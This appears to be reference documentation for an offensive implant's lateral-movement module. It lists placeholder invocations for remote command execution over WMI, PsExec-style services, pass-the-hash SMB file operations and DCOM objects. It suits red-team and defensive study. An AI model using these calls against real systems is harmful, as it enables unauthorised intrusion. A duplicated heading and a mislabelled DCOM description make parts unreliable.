## WMI - Method
#### Overview<br>
Executes a WMI Method on the remote System.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::WMIMethod("Target", "Username", "Password", "WMIClass", "WMIMethod", "Arguments", "Argument Delimiter")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,WMIMethod "Target","Username","Password","WMIClass","WMIMethod","Arguments","Argument Delimiter"`<br>

## WMI - Query
#### Overview<br>
Executes a WMI Query on the remote System.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::WMIQuery("Target", "Username", "Password", "Query")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,WMIQuery "Target","Username","Password","Query"`<br>

## PSExecCommand
#### Overview<br>
Executes a command via Windows Service Creation. Uses passthrough authentication.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PSExecCommand("Target", "Execute", "ComSpec")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PSExecCommand "Target","Execute","ComSpec"`<br>

## PTH SMB Client - List Directory
#### Overview<br>
Lists the contents of a remote directory via Pass-The-Hash. Based off of Invoke-TheHash.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PTHSMBClientList("UNCPath", "Domain", "Username", "Hash")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PTHSMBClientList "UNCPath","Domain","Username","Hash"`<br>

## PTH SMB Client - Get File
#### Overview<br>
Retrieve a file to a remote directory via Pass-The-Hash. Based off of Invoke-TheHash.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PTHSMBClientGet("UNCPathSource","DestinationPath","Domain","Username","Hash")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PTHSMBClientGet "UNCPathSource","DestinationPath","Domain","Username","Hash"`<br>

## PTH SMB Client - Put File
#### Overview<br>
Put a file to a remote directory via Pass-The-Hash. Based off of Invoke-TheHash.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PTHSMBClientPut("SourcePath","UNCPathDestination","Domain","Username","Hash")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PTHSMBClientPut "SourcePath","UNCPathDestination","Domain","Username","Hash"`<br>

## PTH SMB Client - Delete File
#### Overview<br>
Deletes a file from a remote directory via Pass-The-Hash. Based off of Invoke-TheHash.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PTHSMBClientDelete("UNCPathDestination","Domain","Username","Hash")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PTHSMBClientDelete "UNCPathDestination","Domain","Username","Hash"`<br>

## PSExecCommand - PTH
#### Overview<br>
Executes a command through Windows Service Creation via Pass-The-Hash. Based off of Invoke-TheHash.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PTHSMBExec("Target", "Command", "Domain", "Username", "Hash")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PTHSMBExec "Target","Command","Domain","Username","Hash"`<br>

## PSExecCommand - PTH
#### Overview<br>
Executes a command through WMI Win32_Process via Pass-The-Hash. Based off of Invoke-TheHash.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::PTHWMIExec("Target", "Command", "Domain","Username","Hash")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,PTHWMIExec "Target","Command","Domain","Username","Hash"`<br>

## DCOM - Excel DDE
#### Overview<br>
Executes a command through DCOM via Excel's DDE provider.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::DComExcelDDE("Target", "Command", "Arguments")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,DComExcelDDE "Target","Command","Arguments"`<br>

## DCOM - MMC
#### Overview<br>
Executes a command through DCOM via MMC.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::DComMMC("Target", "Command", "Arguments", "IsVisible")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,DComMMC "Target","Command","Arguments","IsVisible"`<br>

## DCOM - ShellWindows
#### Overview<br>
Executes a command through DCOM via ShellWindows.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::DComShellWindows("Target", "Command", "Arguments")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,DComShellWindows "Target","Command","Arguments",`<br>

## DCOM - ShellBrowserWindow
#### Overview<br>
Executes a command through DCOM via MMC.<br>
#### PowerShell<br>
`[WheresMyImplant.Lateral]::DComShellBrowserWindow("Target", "Command", "Arguments")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Lateral,DComShellBrowserWindow "Target","Command","Arguments"`<br>